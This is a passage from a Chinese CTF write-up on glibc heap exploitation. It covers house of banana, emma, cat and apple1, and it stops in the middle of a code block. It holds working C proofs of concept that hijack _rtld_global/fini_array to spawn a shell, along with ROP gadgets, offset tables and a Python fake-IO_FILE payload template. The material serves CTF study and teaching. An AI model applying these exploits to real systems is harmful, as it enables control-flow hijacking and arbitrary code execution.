	__rtld_lock_unlock_recursive (GL(dl_load_lock));
      else
          //nloaded通常为4
	{

	  struct link_map *maps[nloaded];

	  unsigned int i;
	  struct link_map *l;
	  assert (nloaded != 0 || GL(dl_ns)[ns]._ns_loaded == NULL);
	  for (l = GL(dl_ns)[ns]._ns_loaded, i = 0; l != NULL; l = l->l_next)

	    if (l == l->l_real)
	      {
		assert (i < nloaded);

		maps[i] = l;
		l->l_idx = i;
		++i;

		++l->l_direct_opencount;
	      }
	  assert (ns != LM_ID_BASE || i == nloaded);
          //因为ns==0,所以必须i==4,也就是上面的循环要执行四次
	  assert (ns == LM_ID_BASE || i == nloaded || i == nloaded - 1);
	  unsigned int nmaps = i;

	  _dl_sort_maps (maps + (ns == LM_ID_BASE), nmaps - (ns == LM_ID_BASE),
			 NULL, true);

	  __rtld_lock_unlock_recursive (GL(dl_load_lock));

	  for (i = 0; i < nmaps; ++i)
	    {
	      struct link_map *l = maps[i];

	      if (l->l_init_called)//l->l_init_called字段需要大于0
		{

		  l->l_init_called = 0;

		  if (l->l_info[DT_FINI_ARRAY] != NULL
		      || (ELF_INITFINI && l->l_info[DT_FINI] != NULL))
		    {

		      if (__builtin_expect (GLRO(dl_debug_mask)
					    & DL_DEBUG_IMPCALLS, 0))
			_dl_debug_printf ("\ncalling fini: %s [%lu]\n\n",
					  DSO_FILENAME (l->l_name),
					  ns);

		      if (l->l_info[DT_FINI_ARRAY] != NULL)
			{
			  ElfW(Addr) *array =
			    (ElfW(Addr) *) (l->l_addr
					    + l->l_info[DT_FINI_ARRAY]->d_un.d_ptr);
			  unsigned int i = (l->l_info[DT_FINI_ARRAYSZ]->d_un.d_val
					    / sizeof (ElfW(Addr)));//sizeof==8
			  while (i-- > 0)//i最少要为1
			    ((fini_t) array[i]) ();//!!注意此时的i已经--了
			}

----------------------------------------------------------------------------------------
    //后半部分在2.37以后由一个函数实现,不过实现逻辑并未改变,不影响该利用方法
    void
_dl_call_fini (void *closure_map)
{
  struct link_map *map = closure_map;

  /* When debugging print a message first.  */
  if (__glibc_unlikely (GLRO(dl_debug_mask) & DL_DEBUG_IMPCALLS))
    _dl_debug_printf ("\ncalling fini: %s [%lu]\n\n", map->l_name, map->l_ns);

  /* Make sure nothing happens if we are called twice.  */
  map->l_init_called = 0;

  ElfW(Dyn) *fini_array = map->l_info[DT_FINI_ARRAY];
  if (fini_array != NULL)
    {
      ElfW(Addr) *array = (ElfW(Addr) *) (map->l_addr
                                          + fini_array->d_un.d_ptr);
      size_t sz = (map->l_info[DT_FINI_ARRAYSZ]->d_un.d_val
                   / sizeof (ElfW(Addr)));

      while (sz-- > 0)
        ((fini_t) array[sz]) ();
    }
```

函数只截取到最终利用的地方`((fini_t) array[i]) ();`

因此，可以利用large bin attack劫持rtld_global的_ns_loaded指针(指向link_map,和动态链接中使用的link_map是同一个),使其指向一片可控的区域(例如堆)，

并事先在可控区域里伪造好link_map结构体，这样程序exit或者正常退出main函数时，便会执行到伪造的fini_array数组。

此外最终执行的`array[i]) ()`其在一个while循环中，所以只要把i构造恰当，那么就可完成些不太严谨的ROP。

偏移表(2.31)不同libc版本会有差异

| 偏移 | 字段 |
| --- | --- |
| +0 | l_addr |
| +0x18 | l_next |
| +0x28 | l_real |
| +0x110 | l_info[DT_FINI_ARRAY] |
| +0x120 | l_info[DT_FINI_ARRAYSZ] |
| +0x31c位域倒数第四位 | l_init_called |

有四个思路

- 思路1:直接劫持(_rtld_global._dl_ns[0]._ns_loaded)，布局好其他内容，使其调用到 fini_array
- 思路2:伪造(_rtld_global._dl_ns[0]._ns_loaded) 的 第三个next 指针，布局好其他内容，使其调用到 fini_array
- 思路3:直接劫持(_rtld_global._dl_ns[0]._ns_loaded)->l_info[26&&28],l_info[26]控制d_ptr,l_info[28]的d_val字段得大于8(实际上是不可控的size字段,必然满足条件),且d_ptr受到d_val和l_addr影响
- 思路4:修改 link_map->l_addr，根据偏移使其调用到指定区域的函数,可行性不大,因为largebin_attack只能够使l_addr修改为堆地址,**除非在某些特殊情况能够做到任意写l_addr**

## 示例

需要根据环境需要修改偏移，在有些情况下，rtld_global_ptr与libc_base的偏移在本地与远程并不是固定的，可能会在地址的第2字节处发生变化，因此可以爆破256种可能得到远程环境的精确偏移。

### 思路1-poc:

```cpp
#include <stdio.h>
#include <stdlib.h>

void backdoor() {
   puts("you hacked me!!");
   system("/bin/sh");
}

int main() {
   puts("house of banana's poc");
   size_t libc_base = &puts - 0x84420;
   size_t _rtld_global_ptr_addr = libc_base + 0x23a060;
   char *ptr0 = malloc(0x450);
   char *gap = malloc(0x10);
   char *ptr1 = malloc(0x440);
   gap = malloc(0x10);
   char *ptr2 = malloc(0x410);
   gap = malloc(0x10);

   free(ptr0);
   //put ptr9 into large bin
   malloc(0x500);
   free(ptr1); //free ptr1 into unsorted bin
   free(ptr2); //free ptr2 into unsorted bin
   //bk_nextsize = _rtld_global_ptr_addr
   *(size_t *)(ptr0 + 0x18) = _rtld_global_ptr_addr - 0x20;
   malloc(0x410); //large bin attack to  hijack _rtld_global_ptr

   //fake a _rtld_global
   size_t fake_rtld_global_addr = ptr1 - 0x10;
   size_t *fake_rtld_global = (size_t *)ptr1;
   char buf[0x100];
   //the chain's length must >= 4
   fake_rtld_global[1] = &fake_rtld_global[2];//l_next
   fake_rtld_global[3] = fake_rtld_global_addr;//l_real
-------------------------------------------------------------------
   fake_rtld_global[2+3] = &fake_rtld_global[3];
   fake_rtld_global[2+5] = &fake_rtld_global[2];

   fake_rtld_global[3+3] = &fake_rtld_global[8];
   fake_rtld_global[3+5] = &fake_rtld_global[3];

   fake_rtld_global[8+3] = 0;                    //这一块都是在伪造next的接下来三次遍历
   fake_rtld_global[8+5] = &fake_rtld_global[8];//为什么不指向自己绕过,因为退出的条件时l==NULL
												//如果指向自己那就永远无法退出了
-------------------------------------------------------------------
   //fake a fini_array segment
   fake_rtld_global[0x20] = &fake_rtld_global[0x30];
   fake_rtld_global[0x22] = &fake_rtld_global[0x23];
   fake_rtld_global[0x23+1] = 0x8; //func ptrs total len

   fake_rtld_global[0x30] = 0x1A;
   fake_rtld_global[0x31] = 0;
   fake_rtld_global[-2] = &fake_rtld_global[0x32];

   //funcs
   fake_rtld_global[0x32] = backdoor;
//布置l_info[26]和l_info[28]指向的Elf64_Dyn结构体

   fake_rtld_global[0x61] = 0x800000000;//l_init_call,为什么这样设置参考上面的位域声明
}
```

### 思路2-poc:

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
void shell()
{
	system("/bin/sh");
}
uint64_t getLibcBase()
{
	uint64_t to;
	uint64_t from;
	char buf[0x400];

	FILE* file;
	sprintf(buf, "/proc/%d/maps",(int)getpid());
	file = fopen(buf, "r");
	while(fgets(buf, sizeof(buf), file))
	{
		if(strstr(buf,"libc")!=NULL)
		{
		    sscanf(buf, "%lx-%lx", &from, &to);
		    fclose(file);
			return from;
		}
	}
}
int main()
{
	uint64_t libcBase    = getLibcBase();
	uint64_t rtld_global = libcBase+0x23a060;
	uint64_t* next_node = (uint64_t*)(rtld_global-0x48048);
    // distance &_rtld_global &(_rtld_global._dl_ns._ns_loaded->l_next->l_next->l_next)
	uint64_t fake = (uint64_t)malloc(0x470);
	memset((void*)fake,0,0x470);

	*next_node = fake;
    //l_addr==0
	*(uint64_t*)(fake+0x28)  = fake;//l_real

	*(uint64_t*)(fake+0x31c) = 0x1c;//l_init_called

    *(uint64_t*)(fake+0x110) = fake+0x40;//l_info[26]
	*(uint64_t*)(fake+0x48)  = fake+0x58;
	*(uint64_t*)(fake+0x58)  = (uint64_t)shell;

	*(uint64_t*)(fake+0x120) = fake+0x48;//l_info[28]
	*(uint64_t*)(fake+0x50)  = 0x8;
	return 0;

}
```

## 例题

**西湖论剑2020决赛-husk**

# house of emma

## 概要

**简介:**在GLIBC2.34 版本中，本应在 CTF 的 PWN 题中常用 Hook — **free_hook 、** **malloc_hook** 被取消，同时有些题目的限制中，又无法构造出任意地址申请。

因此在新版中各种各样的限制下，迫使转变思想：从以往的 **任意地址申请** **→** **构成任意读写** →**从而 Getshell** ，转变为：在某处写一个可控地址直接 Getshell（借助于 IO_FILE）。显而易见的，后者的所需条件一定是少于前者的。

**利用条件:**

1. 可以任意写一个可控地址（LargeBin Attack,Tcache Stashing Unlink Attack…）
2. 可以触发 IO 流（FSOP,House OF Kiwi）

**利用效果:**控制流

**有效版本:**

## 原理

在 vtable 的合法范围内，存在一个 **_IO_cookie_jumps**：

```c
static const struct _IO_jump_t _IO_cookie_jumps libio_vtable = {
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_file_finish),
  JUMP_INIT(overflow, _IO_file_overflow),
  JUMP_INIT(underflow, _IO_file_underflow),
  JUMP_INIT(uflow, _IO_default_uflow),
  JUMP_INIT(pbackfail, _IO_default_pbackfail),
  JUMP_INIT(xsputn, _IO_file_xsputn),
  JUMP_INIT(xsgetn, _IO_default_xsgetn),
  JUMP_INIT(seekoff, _IO_cookie_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_file_setbuf),
  JUMP_INIT(sync, _IO_file_sync),
  JUMP_INIT(doallocate, _IO_file_doallocate),
  JUMP_INIT(read, _IO_cookie_read),
  JUMP_INIT(write, _IO_cookie_write),
  JUMP_INIT(seek, _IO_cookie_seek),
  JUMP_INIT(close, _IO_cookie_close),
  JUMP_INIT(stat, _IO_default_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue),
};
```

在 vtable 的检测中对具体位置的检测还是比较宽松的,只是检查是否在vtable段内，这使得可以在一定的范围内对 vtable 表的起始位置进行偏移，使其在调用**具体偏移是固定**的情况下，可以通过偏移来调用在 vtable 表中的任意函数，因此考虑将其指定为以下几个函数。

```c
static ssize_t
_IO_cookie_read (FILE *fp, void *buf, ssize_t size)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_read_function_t *read_cb = cfile->__io_functions.read;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (read_cb);
#endif

  if (read_cb == NULL)
    return -1;

  return read_cb (cfile->__cookie, buf, size);
}

static ssize_t
_IO_cookie_write (FILE *fp, const void *buf, ssize_t size)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_write_function_t *write_cb = cfile->__io_functions.write;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (write_cb);
#endif

  if (write_cb == NULL)
    {
      fp->_flags |= _IO_ERR_SEEN;
      return 0;
    }

  ssize_t n = write_cb (cfile->__cookie, buf, size);
  if (n < size)
    fp->_flags |= _IO_ERR_SEEN;

  return n;
}

static off64_t
_IO_cookie_seek (FILE *fp, off64_t offset, int dir)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_seek_function_t *seek_cb = cfile->__io_functions.seek;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (seek_cb);
#endif

  return ((seek_cb == NULL
       || (seek_cb (cfile->__cookie, &offset, dir)
           == -1)
       || offset == (off64_t) -1)
      ? _IO_pos_BAD : offset);
}

static int
_IO_cookie_close (FILE *fp)
{
  struct _IO_cookie_file *cfile = (struct _IO_cookie_file *) fp;
  cookie_close_function_t *close_cb = cfile->__io_functions.close;
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (close_cb);
#endif

  if (close_cb == NULL)
    return 0;

  return close_cb (cfile->__cookie);
}
```

这几个函数内存在任意函数指针调用，且函数指针来源于_IO_cookie_file 结构体，**这个结构体是 _IO_FILE_plus 的扩展**，如果可以控制 IO 的内容，大概率这部分的数据也是可控的，并且其的**第一个参数也是来源于这个结构.也就是可以控制rdi**所以可以把其当做一个类似于 __free_hook 的 Hook 来利用。

结构体定义在glibc/libio/libioP.h中

```c
/* Special file type for fopencookie function.  */
struct _IO_cookie_file
{
  struct _IO_FILE_plus __fp;
  void *__cookie;
  cookie_io_functions_t __io_functions;
};

typedef struct _IO_cookie_io_functions_t
{
  cookie_read_function_t *read;        /* Read bytes.  */
  cookie_write_function_t *write;    /* Write bytes.  */
  cookie_seek_function_t *seek;        /* Seek/tell file position.  */
  cookie_close_function_t *close;    /* Close file.  */
} cookie_io_functions_t;
```

**绕过 PTR_DEMANGLE**

在上面的分析中，暂时忽略了一个可能会存在的问题，也就是在上面代码中函数指针调用前所执行的 PTR_DEMANGLE （指针保护）选项是默认开启的，也就是`cookie_io_functions_t`中的值应该是加密过后的,这意味着需要解决指针加密的问题。

```c
extern uintptr_t __pointer_chk_guard attribute_relro;
#  define PTR_MANGLE(var) \
  (var) = (__typeof (var)) ((uintptr_t) (var) ^ __pointer_chk_guard)
#  define PTR_DEMANGLE(var) PTR_MANGLE (var)
```

根据 **GLIBC Wiki** 上的解释，可以得知这个是 GLIBC 的一项安全功能，用于增加攻击者在 GLIBC 结构中操纵指针（尤其是函数指针）的难度。这时，通过调试可以得知，这个值存在于 TLS 段上，将其 ROR 移位 0x11 后再与指针进行异或。

![](./images/02.webp)

fs[0x30] 的值位于与 libc 相邻的空间中，**这个位置距离 libc 地址的偏移固定**，虽然无法泄露**出这个位置随机值的内容**,但是可以**利用很多方法对其进行写入**：

1. Fastbin Reverse Into Tcache
2. Tcache Stashing Unlink Attack
3. LargeBin Attack

但无论使用什么方法，根本思想：还是让这个本来是随机的、不确定的异或值，转变为已知的地址。而通常在满足能够利用 IO_FILE 的情况下，这个前置要求都能够被满足。

最后因为emma调用链中**rdi是可控**的,所以可以在setcontetxt之前用一些gadget**先由rdi控制rdx**

例如如下两个,分别在2.38和2.31找到的gadget

`mov rdx, qword ptr [rdi + 8]; mov rax, qword ptr [rdi]; mov rdi, rdx; jmp rax;`

`mov rdx, qword ptr [rdi + 8]; mov qword ptr [rsp], rax; call qword ptr [rdx + 0x20];`

### 实操可能的问题

如果我们的选择的是利用house of kiwi来触发stderr的io流函数,在实际操作中，可能因为 stderr 的指针存放在 bss 段上，从而导致无法篡改。

只能使用 exit 来触发 FSOP，但是又会发现如果通过 exit 来触发 FSOP，**会遇到在 exit 中也有调用指针保护的函数指针执行，但此时的异或内容被我们所篡改，使得无法执行正确的函数地址**，且此位置在 FSOP 之前，从而导致程序没有进入 IO 流就发生了错误。

这种时候就可以考虑构造两个 IO_FILE，且后者指针处于前者的 _chains 处，前者用 [GLIBC2.24 之前的 IO_FILE 攻击](https://www.anquanke.com/post/id/216290) 的思想在 __pointer_chk_guard 处写已知内容，后者再用 House_OF_Emma 来进行函数指针调用。

## 例题

**2021湖湘杯-House_OF_Emma**

# house of cat

## 概要

**简介:**House of Cat利用了House of emma的虚表偏移修改思想，通过修改虚表指针的偏移，避免了对需要绕过TLS上 **_pointer_chk_guard**的检测相关的IO函数的调用，转而调用**_IO_wfile_jumps**中的**_IO_wfile_seekoff**函数，然后进入到**_IO_switch_to_wget_mode**函数中来攻击，从而使得攻击条件和利用变得更为简单。并且house of cat在**FSOP**的情况下也是可行的，只需修改虚表指针的偏移来调用**_IO_wfile_seekoff**即可（通常是结合**__malloc_assert**，改vtable为**_IO_wfile_jumps+0x10**）。

**利用条件:**

1. 可以任意写一个可控地址（LargeBin Attack,Tcache Stashing Unlink Attack…）
2. 能够泄露堆地址和libc基址
3. 能够触发IO流(FSOP或触发__malloc_assert,或者程序中存在puts等能进入IO链的函数),执行IO相关函数

**利用效果:**控制流

**有效版本:**ALL

## 原理

在高版本libc中，当攻击条件有限（如不能造成任意地址写）或者libc版本中无hook函数（libc2.34及以后）时，伪造fake_IO进行攻击是一种常见可行的攻击方式，常见的触发IO函数的方式有FSOP、__malloc_assert（当然也可以用puts等函数，**只不过需要任意地址写任意值直接改掉libc中的stdout结构体**），**当进入IO流时会根据vtable指针调用相关的IO函数**，如果在题目中造成任意地址写一个可控地址（如large bin attack、tcache stashing unlink attack、fastbin reverse into tcache），然后伪造fake_IO结构体配合恰当的IO调用链，可以达到控制程序执行流的效果。

House of emma是glibc2.34下常用的攻击手法之一，利用条件只需任意写一个可控地址就可以控制程序执行流，攻击威力十分强大。但是需要攻击位于TLS的**_pointer_chk_guard**，并且远程可能需要爆破TLS偏移。

### vtable检查

在glibc2.24以后加入了对虚函数的检测，在调用虚函数之前首先会检查虚函数地址的合法性。

```c
void _IO_vtable_check (void) attribute_hidden;
static inline const struct _IO_jump_t *
IO_validate_vtable (const struct _IO_jump_t *vtable)
{
  uintptr_t section_length = __stop___libc_IO_vtables -__start___libc_IO_vtables;
  uintptr_t ptr = (uintptr_t) vtable;
  uintptr_t offset = ptr -(uintptr_t)__start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    _IO_vtable_check ();
  return vtable;
}
```

其检查流程为：计算_IO_vtable 段的长度（section_length），用当前虚表指针的地址减去_IO_vtable 段的开始地址，如果vtable相对于开始地址的偏移大于等于section_length，那么就会进入_IO_vtable_check进行更详细的检查，否则的话会正常调用。如果vtable是非法的，进入_IO_vtable_check函数后会触发abort。

虽然对vtable的检查较为严格，但是对于具体位置和具体偏移的检测则是较为宽松的，**可以修改vtable指针为虚表段内的任意位置**，也就是对于某一个**_IO_xxx_jumps**的任意偏移，使得其调用攻击者想要调用的IO函数。

### __malloc_assert与FSOP

在glibc中存在一个函数_malloc_assert，其中会根据vtable表如_IO_xxx_jumps调用IO等相关函数；

**该函数最终会根据`stderr`这个IO结构体进行相关的IO操作**

```c
static void
__malloc_assert (const char *assertion, const char *file, unsigned int line,
         const char *function)
{
  (void) __fxprintf (NULL, "%s%s%s:%u: %s%sAssertion `%s' failed.\n",
             __progname, __progname[0] ? ": " : "",
             file, line,
             function ? function : "", function ? ": " : "",
             assertion);
  fflush (stderr);
  abort ();
}
```

house of kiwi提供了一种调用该函数的思路，可以通过修改topchunk的大小触发，即满足下列条件中的一个

> 1.topchunk的大小小于MINSIZE(0X20)
> 2.prev inuse位为0
> 3.old_top页未对齐

---

下面介绍另一种触发house of cat的方式FSOP

程序中所有的_IO_FILE 结构用_chain连接形成一个单链表，链表的头部则是_IO_list_all

FSOP就是通过劫持_IO_list_all的值（如large bin attack修改）来执行`_IO_flush_all_lockp`函数，**这个函数会根据_IO_list_all刷新链表中的所有文件流，**

在libc中代码如下:

```c
int
_IO_flush_all_lockp (int do_lock)
{
  ...
  fp = (_IO_FILE *) _IO_list_all;
  while (fp != NULL)
  {
       ...
       if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base))
               && _IO_OVERFLOW (fp, EOF) == EOF)
           {
               result = EOF;
          }
        ...
  }
}
```

**其中会调用vtable中的IO函数_IO_OVERFLOW，根据上面所说的虚表偏移可变思想，这个地方的虚表偏移也是可修改的，然后配合伪造IO结构体可以执行house of cat的调用链**

FSOP有三种情况

1. 能从main函数中返回
2. 程序中能执行exit函数
3. libc中执行abort

**第三种情况在高版本中已经删除**;

__malloc_assert则是在malloc中触发，通常是修改top chunk的大小。

### 一种可行的IO调用链

在**_IO_wfile_jumps**结构体中，会根据虚表进行相关的函数调用。

```c
const struct _IO_jump_t _IO_wfile_jumps libio_vtable =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_new_file_finish),
  JUMP_INIT(overflow, (_IO_overflow_t) _IO_wfile_overflow),
  JUMP_INIT(underflow, (_IO_underflow_t) _IO_wfile_underflow),
  JUMP_INIT(uflow, (_IO_underflow_t) _IO_wdefault_uflow),
  JUMP_INIT(pbackfail, (_IO_pbackfail_t) _IO_wdefault_pbackfail),
  JUMP_INIT(xsputn, _IO_wfile_xsputn),
  JUMP_INIT(xsgetn, _IO_file_xsgetn),
  JUMP_INIT(seekoff, _IO_wfile_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_new_file_setbuf),
  JUMP_INIT(sync, (_IO_sync_t) _IO_wfile_sync),
  JUMP_INIT(doallocate, _IO_wfile_doallocate),
  JUMP_INIT(read, _IO_file_read),
  JUMP_INIT(write, _IO_new_file_write),
  JUMP_INIT(seek, _IO_file_seek),
  JUMP_INIT(close, _IO_file_close),
  JUMP_INIT(stat, _IO_file_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue)
};
```

其中**_IO_wfile_seekoff**函数代码如下(**glibc/libio/wfileops.c**)

```c
off64_t
_IO_wfile_seekoff (FILE *fp, off64_t offset, int dir, int mode)
{
  off64_t result;
  off64_t delta, new_offset;
  long int count;

  if (mode == 0)
    return do_ftell_wide (fp);
  int must_be_exact = ((fp->_wide_data->_IO_read_base
            == fp->_wide_data->_IO_read_end)
               && (fp->_wide_data->_IO_write_base
               == fp->_wide_data->_IO_write_ptr));
#需要绕过was_writing的检测
  bool was_writing = ((fp->_wide_data->_IO_write_ptr
               > fp->_wide_data->_IO_write_base)
              || _IO_in_put_mode (fp));

  if (was_writing && _IO_switch_to_wget_mode (fp))
    return WEOF;
......
}
```

其中fp结构体是我们可以伪造的，可以控制fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base来调用_IO_switch_to_wget_mode这个函数，继续跟进代码

```c
int
_IO_switch_to_wget_mode (FILE *fp)
{
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if ((wint_t)_IO_WOVERFLOW (fp, WEOF) == WEOF)
      return EOF;
  ......
}
```

而_IO_WOVERFLOW是glibc里定义的一个宏调用函数

```c
#define _IO_WOVERFLOW(FP, CH) WJUMP1 (__overflow, FP, CH)
#define WJUMP1(FUNC, THIS, X1) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
```

**对_IO_WOVERFLOW没有进行任何检测**，为了便于理解，我们再来看看汇编代码

```
► 0x7f4cae745d30 <_IO_switch_to_wget_mode>       endbr64
  0x7f4cae745d34 <_IO_switch_to_wget_mode+4>     mov    rax, qword ptr [rdi + 0xa0]
  0x7f4cae745d3b <_IO_switch_to_wget_mode+11>    push   rbx
  0x7f4cae745d3c <_IO_switch_to_wget_mode+12>    mov    rbx, rdi
  0x7f4cae745d3f <_IO_switch_to_wget_mode+15>    mov    rdx, qword ptr [rax + 0x20]
  0x7f4cae745d43 <_IO_switch_to_wget_mode+19>    cmp    rdx, qword ptr [rax + 0x18]
  0x7f4cae745d47 <_IO_switch_to_wget_mode+23>    jbe    _IO_switch_to_wget_mode+56                <_IO_switch_to_wget_mode+56>

  0x7f4cae745d49 <_IO_switch_to_wget_mode+25>    mov    rax, qword ptr [rax + 0xe0]
  0x7f4cae745d50 <_IO_switch_to_wget_mode+32>    mov    esi, 0xffffffff
  0x7f4cae745d55 <_IO_switch_to_wget_mode+37>    call   qword ptr [rax + 0x18]
```

主要关注这几句，做了一下几点事情

1. 将[rdi+0xa0]处的内容赋值给rax，为了避免与下面的rax混淆，称之为**rax1**。
2. 将新赋值的[rax1+0x20]处的内容赋值给rdx。
3. 将[rax1+0xe0]处的内容赋值给rax，称之为**rax2**。
4. call调用[rax2+0x18]处的内容。

```
0x7f4cae745d34<_IO_switch_to_wget_mode+4>   mov  rax, qword ptr [rdi+0xa0]
0x7f4cae745d3f<_IO_switch_to_wget_mode+15>  mov  rdx, qword ptr [rax+0x20]
0x7f4cae745d49<_IO_switch_to_wget_mode+25>  mov  rax, qword ptr [rax+0xe0]
0x7f4cae745d55<_IO_switch_to_wget_mode+37>  call  qword ptr [rax+0x18]
```

而rdi此时的状态:

![](./images/03.webp)

可以看到这是一个堆地址，而实际上此时rdi就是伪造的IO结构体的地址，也是可控的。

在造成任意地址写一个堆地址的基础上，这里的寄存器rdi（fake_IO的地址）、rax和rdx都是我们可以控制的，

- 在**开启沙箱**的情况下，假如把最后调用的**[rax + 0x18]设置为setcontext，把rdx设置为可控的堆地址，就能执行srop来读取flag**；
- 如果**未开启沙箱**，则只需把**最后调用的[rax + 0x18]设置为system函数，把fake_IO的头部写入/bin/sh字符串**，就可执行system(“/bin/sh”)

### fake_IO结构体需要绕过的检测

完全按照流程走下来需要满足的条件是

1. fp->_lock是一个可写地址_
2. _(fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)

   || (_IO_vtable_offset (fp) == 0

   ​ && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr

   ​ > fp->_wide_data->_IO_write_base))
3. fp->_mode!=0
4. fp->_wide_data->_IO_write_ptr> fp->_wide_data->_IO_write_base或者_IO_CURRENTLY_PUTTING标志为1
5. fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base

整理一下可以缩减为

```c
mode>0
_wide_data->_IO_read_ptr != _wide_data->_IO_read_end//这个条件不知道是在哪里要求的,我跟着流程似乎并没有找到这个条件
_wide_data->_IO_write_ptr > _wide_data->_IO_write_base
#如果_wide_data=fake_io_addr+0x30，其实也就是fp->_IO_save_base < f->_IO_backup_base
fp->_lock是一个可写地址（堆地址、libc中的可写地址）
```

### 攻击流程

1.修改**_IO_list_all**为可控地址（**FSOP**）或修改**stderr**为可控地址(**__malloc_assert**)。
2.在上一步的可控地址中伪造**fake_IO结构体**(也可以在任意地址写的情况下修改**stderr、stdout**等结构体)。
3.通过**FSOP**或**malloc**触发攻击。

![](./images/04.webp)

### 模板

house of cat的模板，原理参照上图。伪造IO结构体时只需修改**fake_io_addr**地址，**_IO_save_end**为想要调用的函数，**_IO_backup_base**为执行函数时的rdx，以及修改_flags为执行函数时的rdi;FSOP和利用__malloc_assert触发house of cat的情况不同，

需要具体问题具体调整（**FSOP需将vtable改为IO_wfile_jumps+0x30**）

```py
fake_io_addr=heapbase+0xb00 # 伪造的fake_IO结构体的地址
next_chain = 0
fake_IO_FILE=p64(rdi)         #_flags=rdi
fake_IO_FILE+=p64(0)*7
fake_IO_FILE +=p64(1)+p64(2) # rcx!=0(FSOP)
fake_IO_FILE +=p64(fake_io_addr+0xb0)#_IO_backup_base=rdx
fake_IO_FILE +=p64(call_addr)#_IO_save_end=call addr(call setcontext/system)
fake_IO_FILE = fake_IO_FILE.ljust(0x68, '\x00')
fake_IO_FILE += p64(0)  # _chain
fake_IO_FILE = fake_IO_FILE.ljust(0x88, '\x00')
fake_IO_FILE += p64(heapbase+0x1000)  # _lock = a writable address
fake_IO_FILE = fake_IO_FILE.ljust(0xa0, '\x00')
fake_IO_FILE +=p64(fake_io_addr+0x30)#_wide_data,rax1_addr
fake_IO_FILE = fake_IO_FILE.ljust(0xc0, '\x00')
fake_IO_FILE += p64(1) #mode=1
fake_IO_FILE = fake_IO_FILE.ljust(0xd8, '\x00')
fake_IO_FILE += p64(libcbase+0x2160c0+0x10)  # vtable=IO_wfile_jumps+0x10/0x30
fake_IO_FILE +=p64(0)*6
fake_IO_FILE += p64(fake_io_addr+0x40)  # rax2_addr
```

## 例题

**2022强网-house of cat**

# house of apple1

## 概要

**简介:**house of apple1利用largebin attack 修改_IO_list_all,然后主要是利用控制_wide_data字段,以及vtable偏移调用_IO_wstrn_jumps,从而做到修改内存为已知值

`house of apple1` 的利用链可以在任意地址写堆地址，相当于再一次`largebin attack`的效果。因此，`house of apple1` 需要和其他方法结合而进行后续的`FSOP`利用。

**利用条件:**

1. 程序从`main`函数返回或能调用`exit`函数
2. 能够泄露堆地址和libc基址
3. 能使用一次`largebin attack`（一次即可）
4. 能够触发IO流(FSOP或触发__malloc_assert,或者程序中存在puts等能进入IO链的函数),执行IO相关函数

**利用效果:**任意地址写堆地址—>控制流

**有效版本:**2.36及以前

**失效原因:**2.37开始,不再存在_IO_wstrn_overflow函数,甚至去除了整个_IO_wstrn_jumps

## 原理

**前言:**众所周知，`glibc`高版本逐渐移除了`__malloc_hook/__free_hook/__realloc_hook`等等一众`hook`全局变量，`ctf`中`pwn`题对`hook`钩子的利用将逐渐成为过去式。而想要在高版本利用成功，基本上就离不开对`IO_FILE`结构体的伪造与`IO`流的攻击。之前很多师傅都提出了一些优秀的攻击方法，比如house of pig,house of kiwi和 house of emma等。

其中，`house of pig`除了需要劫持`IO_FILE`结构体，还需要劫持`tcache_perthread_struct`结构体或者能控制任意地址分配；`house of kiwi`则至少需要修改三个地方的值：`_IO_helper_jumps + 0xA0`和`_IO_helper_jumps + 0xA8`，另外还要劫持`_IO_file_jumps + 0x60`处的`_IO_file_sync`指针；而`house of emma`则至少需要修改两个地方的值，一个是`tls`结构体的`point_guard`(或者想办法泄露出来)，另外需要**伪造一个`IO_FILE`或替换`vtable`为`xxx_cookie_jumps`的地址。**

总的来看，如果想使用上述方法成功地攻击`IO`，至少需要两次写或者一次写和一次任意地址读。而在只给一次任意地址写（如一次`largebin attack`）的情景下是很难利用成功的。

`largebin attack`是高版本中为数不多的可以任意地址写一个堆地址的方法，并常常和上述三种方法结合起来利用。本文将给出一种新的利用方法，在仅使用一次`largebin attack`并限制读写次数的条件下进行`FSOP`利用。顺便说一下，house of banana 也只需要一次`largebin attack`，但是其攻击的是`rtld_global`结构体，而不是`IO`流。

---

当程序从`main`函数返回或者执行`exit`函数的时候，均会调用`fcloseall`函数，该调用链为：

- exit
  - fcloseall
    - _IO_cleanup
      - _IO_flush_all_lockp(_IO_flush_all)
        - _IO_OVERFLOW

最后会遍历`_IO_list_all`存放的每一个`IO_FILE`结构体，如果满足条件的话，会调用每个结构体中`vtable->_overflow`函数指针指向的函数。

使用`largebin attack`可以劫持`_IO_list_all`变量，将其替换为伪造的`IO_FILE`结构体，而在此时，我们其实仍可以继续利用某些`IO`流函数去修改其他地方的值。要想修改其他地方的值，就离不开`_IO_FILE`的一个成员`_wide_data`的利用

在伪造`_IO_FILE`结构体的时候，伪造`_wide_data`变量，然后通过某些函数，比如`_IO_wstrn_overflow`就可以将已知地址空间上的某些值修改为一个已知值。

**glibc/libio/vswprintf.c**

```c
static wint_t
